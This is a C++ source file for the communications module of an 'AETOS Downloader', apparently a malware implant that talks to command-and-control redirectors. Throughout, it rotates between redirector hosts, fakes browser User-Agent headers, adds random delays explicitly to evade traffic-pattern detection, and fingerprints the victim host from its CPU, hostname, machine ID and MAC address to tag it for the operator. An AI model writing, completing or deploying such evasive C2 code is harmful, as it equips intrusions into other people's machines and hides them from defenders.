/*
 * AETOS Downloader — Communications Module Implementation
 * ─────────────────────────────────────────────────────────
 * HTTPS communication with redirector rotation, browser-mimicking
 * traffic patterns, and hardware-based agent identification.
 */

#include "comms.h"
#include "config.h"
#include "crypto.h"

#include <algorithm>
#include <chrono>
#include <cstring>
#include <curl/curl.h>
#include <fstream>
#include <ifaddrs.h>
#include <net/if.h>
#include <random>
#include <sstream>
#include <sys/ioctl.h>
#include <thread>
#include <unistd.h>


namespace aetos {
namespace comms {

// ─── Internal Implementation
// ──────────────────────────────────────────────────

struct CommsManager::Impl {
  CURL *curl_handle;
  size_t active_redirector_idx;
  std::vector<std::pair<std::string, std::string>> persistent_headers;
  std::mt19937 rng;
  bool initialized;

  Impl() : curl_handle(nullptr), active_redirector_idx(0), initialized(false) {
    // Seed RNG with high-resolution timestamp + PID for uniqueness
    auto seed =
        std::chrono::high_resolution_clock::now().time_since_epoch().count();
    seed ^= static_cast<uint64_t>(getpid()) << 32;
    rng.seed(static_cast<unsigned int>(seed));
  }
};

// curl write callback — appends received data to a std::string
static size_t write_callback(char *ptr, size_t size, size_t nmemb,
                             void *userdata) {
  std::string *response = static_cast<std::string *>(userdata);
  size_t total = size * nmemb;
  response->append(ptr, total);
  return total;
}

// ─── Constructor / Destructor
// ─────────────────────────────────────────────────

CommsManager::CommsManager() : pimpl_(std::make_unique<Impl>()) {}

CommsManager::~CommsManager() { shutdown(); }

// ─── Initialization
// ────────────────────────────────────────────────────────────

bool CommsManager::initialize() {
  if (pimpl_->initialized)
    return true;

  // Global curl init (thread-safe flag)
  CURLcode res = curl_global_init(CURL_GLOBAL_DEFAULT);
  if (res != CURLE_OK)
    return false;

  pimpl_->curl_handle = curl_easy_init();
  if (!pimpl_->curl_handle) {
    curl_global_cleanup();
    return false;
  }

  // Randomize starting redirector index
  if (!config::REDIRECTORS.empty()) {
    std::uniform_int_distribution<size_t> dist(0,
                                               config::REDIRECTORS.size() - 1);
    pimpl_->active_redirector_idx = dist(pimpl_->rng);
  }

  pimpl_->initialized = true;
  return true;
}

// ─── Redirector Connection
// ─────────────────────────────────────────────────────

bool CommsManager::connect_to_redirector() {
  if (!pimpl_->initialized || config::REDIRECTORS.empty())
    return false;

  size_t attempts = 0;
  size_t total_redirectors = config::REDIRECTORS.size();
  size_t start_idx = pimpl_->active_redirector_idx;

  // Try each redirector with retries
  for (size_t r = 0; r < total_redirectors; r++) {
    size_t idx = (start_idx + r) % total_redirectors;
    pimpl_->active_redirector_idx = idx;

    for (int retry = 0; retry < config::MAX_RETRIES_PER_HOST; retry++) {
      // Attempt a lightweight GET to verify connectivity
      HttpResponse resp = get("/");

      if (resp.status_code >= 200 && resp.status_code < 500) {
        // Any HTTP response means the redirector is alive
        // (404 is fine — the point is the server responded)
        return true;
      }

      attempts++;

      // Jittered delay before retry
      apply_request_jitter();
    }
  }

  return false; // All redirectors exhausted
}

// ─── HTTP POST
// ─────────────────────────────────────────────────────────────────

HttpResponse CommsManager::post(const std::string &endpoint,
                                const std::vector<uint8_t> &body,
                                const std::string &content_type) {
  HttpResponse response;
  if (!pimpl_->initialized || !pimpl_->curl_handle)
    return response;

  // Apply jitter between requests to avoid traffic pattern detection
  apply_request_jitter();

  std::string url = build_url(endpoint);
  std::string resp_body;

  // Reset curl handle for new request
  curl_easy_reset(pimpl_->curl_handle);

  // Set URL
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_URL, url.c_str());

  // POST method
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_POST, 1L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_POSTFIELDS, body.data());
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_POSTFIELDSIZE,
                   static_cast<long>(body.size()));

  // Content-Type header
  struct curl_slist *headers = nullptr;
  std::string ct_header = "Content-Type: " + content_type;
  headers = curl_slist_append(headers, ct_header.c_str());

  // Apply browser-mimicking headers
  std::string ua = select_user_agent();
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_USERAGENT, ua.c_str());

  for (const auto &hdr : config::EXTRA_HEADERS) {
    std::string h = hdr.first + ": " + hdr.second;
    headers = curl_slist_append(headers, h.c_str());
  }

  // Apply persistent headers
  for (const auto &hdr : pimpl_->persistent_headers) {
    std::string h = hdr.first + ": " + hdr.second;
    headers = curl_slist_append(headers, h.c_str());
  }

  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_HTTPHEADER, headers);

  // Response callback
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_WRITEFUNCTION, write_callback);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_WRITEDATA, &resp_body);

  // Timeouts
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_CONNECTTIMEOUT,
                   config::CONNECT_TIMEOUT);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_TIMEOUT,
                   config::TRANSFER_TIMEOUT);

  // TLS settings — verify peer certificate
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_SSL_VERIFYPEER, 1L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_SSL_VERIFYHOST, 2L);

  // Follow redirects (up to 3)
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_FOLLOWLOCATION, 1L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_MAXREDIRS, 3L);

  // Disable signal-based timeout handling (thread safety)
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_NOSIGNAL, 1L);

  // Perform request
  CURLcode res = curl_easy_perform(pimpl_->curl_handle);

  if (res == CURLE_OK) {
    long http_code = 0;
    curl_easy_getinfo(pimpl_->curl_handle, CURLINFO_RESPONSE_CODE, &http_code);
    response.status_code = http_code;
    response.body = std::move(resp_body);
    response.success = (http_code >= 200 && http_code < 300);

    char *ct = nullptr;
    curl_easy_getinfo(pimpl_->curl_handle, CURLINFO_CONTENT_TYPE, &ct);
    if (ct)
      response.content_type = ct;
  }

  curl_slist_free_all(headers);
  return response;
}

// ─── HTTP GET
// ──────────────────────────────────────────────────────────────────

HttpResponse CommsManager::get(const std::string &endpoint) {
  HttpResponse response;
  if (!pimpl_->initialized || !pimpl_->curl_handle)
    return response;

  apply_request_jitter();

  std::string url = build_url(endpoint);
  std::string resp_body;

  curl_easy_reset(pimpl_->curl_handle);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_URL, url.c_str());
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_HTTPGET, 1L);

  // User-Agent rotation
  std::string ua = select_user_agent();
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_USERAGENT, ua.c_str());

  // Standard headers
  struct curl_slist *headers = nullptr;
  for (const auto &hdr : config::EXTRA_HEADERS) {
    std::string h = hdr.first + ": " + hdr.second;
    headers = curl_slist_append(headers, h.c_str());
  }
  for (const auto &hdr : pimpl_->persistent_headers) {
    std::string h = hdr.first + ": " + hdr.second;
    headers = curl_slist_append(headers, h.c_str());
  }
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_HTTPHEADER, headers);

  // Response
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_WRITEFUNCTION, write_callback);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_WRITEDATA, &resp_body);

  // Timeouts and TLS
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_CONNECTTIMEOUT,
                   config::CONNECT_TIMEOUT);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_TIMEOUT,
                   config::TRANSFER_TIMEOUT);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_SSL_VERIFYPEER, 1L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_SSL_VERIFYHOST, 2L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_FOLLOWLOCATION, 1L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_MAXREDIRS, 3L);
  curl_easy_setopt(pimpl_->curl_handle, CURLOPT_NOSIGNAL, 1L);

  CURLcode res = curl_easy_perform(pimpl_->curl_handle);

  if (res == CURLE_OK) {
    long http_code = 0;
    curl_easy_getinfo(pimpl_->curl_handle, CURLINFO_RESPONSE_CODE, &http_code);
    response.status_code = http_code;
    response.body = std::move(resp_body);
    response.success = (http_code >= 200 && http_code < 300);

    char *ct = nullptr;
    curl_easy_getinfo(pimpl_->curl_handle, CURLINFO_CONTENT_TYPE, &ct);
    if (ct)
      response.content_type = ct;
  }

  curl_slist_free_all(headers);
  return response;
}

// ─── Redirector Management
// ─────────────────────────────────────────────────────

std::string CommsManager::get_active_redirector() const {
  if (config::REDIRECTORS.empty())
    return "";
  return config::REDIRECTORS[pimpl_->active_redirector_idx];
}

void CommsManager::rotate_redirector() {
  if (config::REDIRECTORS.empty())
    return;
  pimpl_->active_redirector_idx =
      (pimpl_->active_redirector_idx + 1) % config::REDIRECTORS.size();
}

// ─── Headers
// ──────────────────────────────────────────────────────────────────

void CommsManager::set_persistent_header(const std::string &key,
                                         const std::string &value) {
  // Update existing or add new
  for (auto &hdr : pimpl_->persistent_headers) {
    if (hdr.first == key) {
      hdr.second = value;
      return;
    }
  }
  pimpl_->persistent_headers.emplace_back(key, value);
}

void CommsManager::clear_persistent_headers() {
  pimpl_->persistent_headers.clear();
}

// ─── Shutdown
// ──────────────────────────────────────────────────────────────────

void CommsManager::shutdown() {
  if (pimpl_->curl_handle) {
    curl_easy_cleanup(pimpl_->curl_handle);
    pimpl_->curl_handle = nullptr;
  }
  if (pimpl_->initialized) {
    curl_global_cleanup();
    pimpl_->initialized = false;
  }
  pimpl_->persistent_headers.clear();
}

// ─── Private Helpers
// ──────────────────────────────────────────────────────────

std::string CommsManager::build_url(const std::string &endpoint) const {
  if (config::REDIRECTORS.empty())
    return "";
  const std::string &host = config::REDIRECTORS[pimpl_->active_redirector_idx];
  return "https://" + host + endpoint;
}

std::string CommsManager::select_user_agent() const {
  if (config::USER_AGENTS.empty()) {
    return "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36";
  }
  std::uniform_int_distribution<size_t> dist(0, config::USER_AGENTS.size() - 1);
  return config::USER_AGENTS[dist(pimpl_->rng)];
}

void CommsManager::apply_browser_headers(void *curl_handle) const {
  // This is handled inline in post/get methods via EXTRA_HEADERS
}

void CommsManager::apply_request_jitter() const {
  // Add randomized delay between 100ms and 2000ms to mimic human browsing
  std::uniform_int_distribution<int> dist(100, 2000);
  int delay_ms = dist(pimpl_->rng);
  std::this_thread::sleep_for(std::chrono::milliseconds(delay_ms));
}

// ─── Agent ID Generation
// ──────────────────────────────────────────────────────

std::string generate_agent_id() {
  std::string fingerprint;

  // Component 1: CPU model string
  std::ifstream cpuinfo("/proc/cpuinfo");
  if (cpuinfo.is_open()) {
    std::string line;
    while (std::getline(cpuinfo, line)) {
      if (line.find("model name") != std::string::npos) {
        fingerprint += line;
        break;
      }
    }
  }

  // Component 2: Hostname
  char hostname[256] = {0};
  gethostname(hostname, sizeof(hostname) - 1);
  fingerprint += hostname;

  // Component 3: Machine ID (unique per installation)
  std::ifstream machine_id("/etc/machine-id");
  if (machine_id.is_open()) {
    std::string mid;
    std::getline(machine_id, mid);
    fingerprint += mid;
  }

  // Component 4: Primary MAC address
  struct ifaddrs *ifaddr = nullptr;
  if (getifaddrs(&ifaddr) == 0) {
    for (auto *ifa = ifaddr; ifa != nullptr; ifa = ifa->ifa_next) {
      if (ifa->ifa_addr == nullptr)
        continue;
      if (ifa->ifa_addr->sa_family != AF_PACKET)
        continue;
      std::string name(ifa->ifa_name);
      if (name == "lo")
        continue;

      int sock = socket(AF_INET, SOCK_DGRAM, 0);
      if (sock >= 0) {
        struct ifreq ifr;
        memset(&ifr, 0, sizeof(ifr));
        strncpy(ifr.ifr_name, ifa->ifa_name, IFNAMSIZ - 1);
        if (ioctl(sock, SIOCGIFHWADDR, &ifr) == 0) {
          unsigned char *mac = (unsigned char *)ifr.ifr_hwaddr.sa_data;
          char mac_str[18];
          snprintf(mac_str, sizeof(mac_str), "%02x:%02x:%02x:%02x:%02x:%02x",
                   mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
          fingerprint += mac_str;
        }
        close(sock);
      }
      break; // Only first non-loopback interface
    }
    freeifaddrs(ifaddr);
  }

  // Hash the fingerprint to produce a consistent, fixed-length agent ID
  auto hash = crypto::sha256(fingerprint);
  return crypto::to_hex(hash).substr(0, 32); // 32-char hex ID
}

// ─── Base64 Encoding
// ──────────────────────────────────────────────────────────

static const char B64_TABLE[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

std::string base64_encode(const std::vector<uint8_t> &data) {
  std::string result;
  result.reserve(((data.size() + 2) / 3) * 4);

  for (size_t i = 0; i < data.size(); i += 3) {
    unsigned int b = (data[i] << 16) & 0xFF0000;
    if (i + 1 < data.size())
      b |= (data[i + 1] << 8) & 0x00FF00;
    if (i + 2 < data.size())
      b |= data[i + 2] & 0x0000FF;

    result.push_back(B64_TABLE[(b >> 18) & 0x3F]);
    result.push_back(B64_TABLE[(b >> 12) & 0x3F]);
    result.push_back((i + 1 < data.size()) ? B64_TABLE[(b >> 6) & 0x3F] : '=');
    result.push_back((i + 2 < data.size()) ? B64_TABLE[b & 0x3F] : '=');
  }

  return result;
}

std::vector<uint8_t> base64_decode(const std::string &encoded) {
  static const unsigned char DECODE_TABLE[256] = {
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 62, 64, 64, 64, 63, 52, 53, 54, 55, 56, 57,
      58, 59, 60, 61, 64, 64, 64, 64, 64, 64, 64, 0,  1,  2,  3,  4,  5,  6,
      7,  8,  9,  10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24,
      25, 64, 64, 64, 64, 64, 64, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36,
      37, 38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64, 64,
      64, 64, 64, 64,
  };

  std::vector<uint8_t> result;
  result.reserve(encoded.size() * 3 / 4);

  unsigned int buf = 0;
  int bits_collected = 0;

  for (char c : encoded) {
    if (c == '=' || c == '\n' || c == '\r')
      continue;
    unsigned char val = DECODE_TABLE[static_cast<unsigned char>(c)];
    if (val >= 64)
      continue;

    buf = (buf << 6) | val;
    bits_collected += 6;

    if (bits_collected >= 8) {
      bits_collected -= 8;
      result.push_back(static_cast<uint8_t>((buf >> bits_collected) & 0xFF));
    }
  }

  return result;
}

} // namespace comms
} // namespace aetos
